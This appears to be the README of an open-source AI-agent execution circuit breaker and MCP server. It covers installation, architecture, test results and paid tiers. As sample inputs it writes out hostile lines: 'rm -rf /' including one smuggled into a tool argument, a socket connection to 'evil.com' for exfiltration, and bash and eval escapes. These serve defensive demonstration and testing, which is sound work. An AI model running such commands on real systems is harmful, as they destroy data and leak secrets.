<!-- hol-install-block:v2 slug=mvikmanners/aw1-circuit-breaker -->
Install with [HOL Guard](https://hol.org/guard/docs/plugin-scanner/install-with-hol-guard), which checks the [HOL listing](https://hol.org/registry/plugins/mvikmanners%2Faw1-circuit-breaker) and asks before each runtime:

```sh
hol-guard plugin install mvikmanners/aw1-circuit-breaker --apply
```

Get HOL Guard with `pipx install hol-guard` or `uv tool install hol-guard`.

<details>
<summary>Install with each runtime's own CLI</summary>

| Runtime | Commands |
| --- | --- |
| Claude Code | `claude plugin marketplace add mvikmanners/aw1-circuit-breaker`<br>`claude plugin install aw1-circuit-breaker@aw1-circuit-breaker` |
| Codex | `codex plugin marketplace add mvikmanners/aw1-circuit-breaker`<br>`codex plugin add aw1-circuit-breaker@aw1-circuit-breaker` |

</details>
<!-- /hol-install-block -->

# AW-1 Circuit Breaker (`v2.3.0-kernel`)

[![HOL Guard](https://img.shields.io/endpoint?url=https%3A%2F%2Fhol.org%2Fapi%2Fregistry%2Fbadges%2Fplugin%3Fslug%3Dmvikmanners%252Faw1-circuit-breaker%26metric%3Drelease)](https://hol.org/registry/plugins/mvikmanners%2Faw1-circuit-breaker?utm_source=hol_marketplace&utm_medium=plugins_badge&utm_campaign=plugins&utm_content=mvikmanners%2Faw1-circuit-breaker)
[![mcptry](https://mcptry.com/badge/io.github.MvikManners/aw1-circuit-breaker)](https://mcptry.com/servers/io.github.MvikManners/aw1-circuit-breaker)
[![Glama](https://glama.ai/mcp/servers/mvikmanners/aw1-circuit-breaker/badge)](https://glama.ai/mcp/servers/mvikmanners/aw1-circuit-breaker)
[![Glama Score](https://glama.ai/mcp/servers/MvikManners/aw1-circuit-breaker/badges/score.svg)](https://glama.ai/mcp/servers/MvikManners/aw1-circuit-breaker)

[![PyPI version](https://img.shields.io/pypi/v/aw1-circuit-breaker.svg?color=blue)](https://pypi.org/project/aw1-circuit-breaker/)
[![License: Apache-2.0](https://img.shields.io/badge/License-Apache--2.0-blue.svg)](https://www.apache.org/licenses/LICENSE-2.0)
[![Latency](https://img.shields.io/badge/AST%20Evaluation-%3C0.2ms-brightgreen.svg)]()
[![AW-1 Sovereign Circuit Breaker MCP server](https://mcprush.com/badge/aw-1-sovereign-circuit-breaker-mcp/card.svg)](https://mcprush.com/to/aw-1-sovereign-circuit-breaker-mcp?ref=badge)

> Deterministic, out-of-band AI execution circuit breaker, `gVisor` sandbox (`runsc` + `τ_exec`), and `BPF-LSM` Kernel Guardian for autonomous AI agents, tool dispatch pipelines, and MCP servers.

---

## ⚡ 10-Second Test Drive (Zero-Install)

```bash
uvx aw1-circuit-breaker --demo
```

Or verify an arbitrary snippet:

```bash
uvx aw1-circuit-breaker verify "subprocess.run(['rm', '-rf', '/'])"
```

## Quick Start & CLI (`v2.3.0-kernel`)

```bash
python3 -m aw1_daemon.cli status
python3 -m aw1_daemon.cli status --json
python3 -m aw1_daemon.cli exec echo "Sovereign workspace operational"
```

## Installation & Running the MCP Server

```bash
pip install -r requirements.txt
python mcp_server.py
```

Or via `uvx`:

```bash
uvx mcp_server.py
```

### MCP Client Configuration

Remote gateway (SSE):

```json
{
  "mcpServers": {
    "aw1-circuit-breaker": {
      "type": "http",
      "url": "[https://p20.laveto.net/wisdom/mcp/sse](https://p20.laveto.net/wisdom/mcp/sse)"
    }
  }
}
```

Local stdio server:

```json
{
  "mcpServers": {
    "aw1-circuit-breaker": {
      "command": "python",
      "args": ["mcp_server.py"]
    }
  }
}
```

---

## Phase 1–4 Endpoint & Kernel Defense Architecture

| Phase / Component | Module(s) | Mechanism | Enforcement |
| :--- | :--- | :--- | :--- |
| **Phase 1: Layer 0 AST** | `aw1_daemon/core.py` | Pre-execution AST deconstruction & bounded unpacking (`D_max = 5`) | Blocks obfuscated `Base64`, dynamic `eval()`/`exec()`, & destructive shell calls (`GATE_7_SHELL_CONTAINMENT`) |
| **Phase 2: PathGuard** | `aw1_daemon/core.py` | Workspace jail & sensitive-target guard | Blocks credential paths (e.g., `~/.ssh`, `.env`), symlink escapes, and `../` traversal (`PATH_GUARD_CONTAINMENT`) |
| **Phase 3: gVisor & `τ_exec`** | `aw1_daemon/sandbox_runner.py` | Single-use HMAC-SHA256 tokens (`TTL <= 250 ms`), OCI `runsc` profile, `tmpfs`, `--network=none` | Prevents TOCTOU parameter mutation & wipes ephemeral scratch on exit (automatic fallback without `runsc`) |
| **Phase 4: BPF-LSM Guardian** | `aw1_daemon/kernel_guardian.py`, `aw1_daemon/aw1_lsm.bpf.c` | eBPF/LSM probes (`bprm_check_security`, `socket_connect`, `sys_enter_execve`) + CO-RE build helper | Denies uncleared `execve`, external `socket_connect`, and sensitive `openat`; allows loopback (`127.0.0.1` / `::1`) |
| **Forensic Ledger** | `aw1_daemon/forensic_logger.py` | SQLite sink (`daemon_security_incidents`) | Seals containment events with SHA-256 dossier digests |

### Activating `gVisor` & `LIVE_BPF_LSM` on a Linux Host

On shared or unprivileged hosts, `SandboxRunner` uses its ephemeral scratch fallback with post-execution wipes and `KernelGuardian` operates in `USERSPACE_MIRROR` mode. On a dedicated Linux host with BTF (`vmlinux`), `clang`/`llvm`, `bpftool`, kernel headers, and `runsc`:

```bash
python3 -c "from aw1_daemon.kernel_guardian import KernelGuardian; g = KernelGuardian(); print(g.capabilities); print(g.compile_bpf_object('/tmp/aw1_lsm.bpf.o'))"
```

---

## Exploit Interception in Action

| Attack Vector | Attacker Strategy | LLM Guardrail Result | AW-1 Circuit Breaker |
| :--- | :--- | :--- | :--- |
| **Dynamic Execution** | `eval(compile(...))` | Evades semantic filters | **Tripped (`RESTRICTED_INVOCATION` / `GATE_7_SHELL_CONTAINMENT`)** |
| **Shell Escapes** | `subprocess.Popen(['bash', ...])` | Masked as system task | **Tripped (`UNAUTHORIZED_MODULE_IMPORT` / `GATE_7_SHELL_CONTAINMENT`)** |
| **Lateral Exfiltration** | `socket.connect(('evil.com', 443))` | Disguised as HTTP fetch | **Tripped (`UNAUTHORIZED_MODULE_IMPORT` / egress policy)** |

Run the showcase:

```bash
python examples/exploit_showcase.py
```

## Framework Integration (LangGraph Example)

```python
from examples.langgraph_adapter import execute_agent_action, CircuitBreakerException

# Guard autonomous agent tool dispatches
try:
    execute_agent_action(bash_tool, "bash_tool", {"cmd": "cat log.txt; rm -rf /"})
except CircuitBreakerException as blocked:
    print(f"Tool call halted: {blocked}")
```

---

## Verification & Benchmarks

### Endpoint & Kernel Defense Suite (`36 / 36` Passed)

```bash
python3 tests/test_daemon.py && \
python3 tests/test_kernel_guardian.py && \
python3 tests/test_unified_daemon.py && \
python3 tests/test_cli.py && \
python3 tests/test_daemon_routes.py
```

| Suite | Result | Time | Scope |
| :--- | :---: | :---: | :--- |
| `tests/test_daemon.py` | `12 / 12` | `0.286s` | AST injection, `PathGuard` symlink/path blocks, `gVisor` profile & wipe, `τ_exec` TTL/replay/TOCTOU |
| `tests/test_kernel_guardian.py` | `10 / 10` | `0.051s` | Host capability probe, `250 ms` TTL expiry, `execve` / `socket_connect` / `openat` denials, loopback allow |
| `tests/test_unified_daemon.py` | `6 / 6` | `0.666s` | End-to-end Phase 1–4 pipeline, PID revocation, SQLite sink, polymorphic `eval()` & egress |
| `tests/test_cli.py` | `4 / 4` | `0.279s` | CLI `exec` clearance/containment and `status` JSON reporting |
| `tests/test_daemon_routes.py` | `4 / 4` | `0.220s` | Standalone Flask Blueprint `/status`, `/incidents`, `/inspect` auth (`401`) & containment (`403`) |

> Note: `tests/test_daemon_routes.py` stays local/air-gapped under the pre-commit policy rather than being committed to `main`.

### Runtime Latency Telemetry

*Sample Size: 1,000 synthetic iterations per test vector on Debian Python 3.13.*

| Evaluation Target | p50 Latency | p95 Latency | p99 Latency | Status |
| :--- | :---: | :---: | :---: | :--- |
| **AST Inspection (Benign Payload)** | **0.0889 ms** | `0.1298 ms` | `0.1645 ms` | `< 0.2 ms` Overhead |
| **AST Inspection (Adversarial Exploit)** | **0.0520 ms** | `0.0919 ms` | `0.1051 ms` | Instant Breakout Halt |
| **Shell Argument Injection Guard** | **0.0051 ms** | `0.0096 ms` | `0.0195 ms` | Sub-20 µs Inspection |

Reproduce locally:

```bash
python benchmark.py
```

---

## 💳 Cloud Gateway & Commercial Licensing

While the open-source AST circuit breaker runs entirely local with sub-0.2ms overhead, enterprise teams and autonomous agent labs can connect to the hosted **AW-1 Sovereign Cloud Gateway** at `https://p20.laveto.net/wisdom` for centralized policy orchestration, statutory audit compliance (BoB & Botswana DPA 2018), and hardware TEE attestation tokens.

| Tier | Price | Monthly Quota | Features | Checkout |
| :--- | :--- | :--- | :--- | :--- |
| **Developer Pro** | **BWP 650.00 / mo** ($49 USD) | 100,000 Verified Audits | 1 commercial license key, offline HMAC validation, Layer 0 AST unpacker, community support | [👉 Subscribe Now](https://p20.laveto.net/wisdom/buy) |
| **Team / Startup** | **BWP 2,650.00 / mo** ($199 USD) | 1,000,000 Verified Audits | 5 developer seat keys, Redis distributed state sync, rolling velocity caps, priority alerts | [👉 Subscribe Team](https://p20.laveto.net/wisdom/buy?tier=team) |
| **Enterprise Dedicated** | **BWP 13,200.00 / mo** ($990 USD) | Unlimited Verified Audits | Dedicated gateway tenant, custom statutory risk lenses, SLA guarantees, SHA-256 Decision Assurance Dossiers | [💬 Contact Enterprise](mailto:command@laveto.net) |

*Self-hosted open-source circuit breaking remains 100% free under the Apache-2.0 license.*

## License

Licensed under the [Apache License, Version 2.0](https://www.apache.org/licenses/LICENSE-2.0). See [LICENSE](LICENSE) for details.
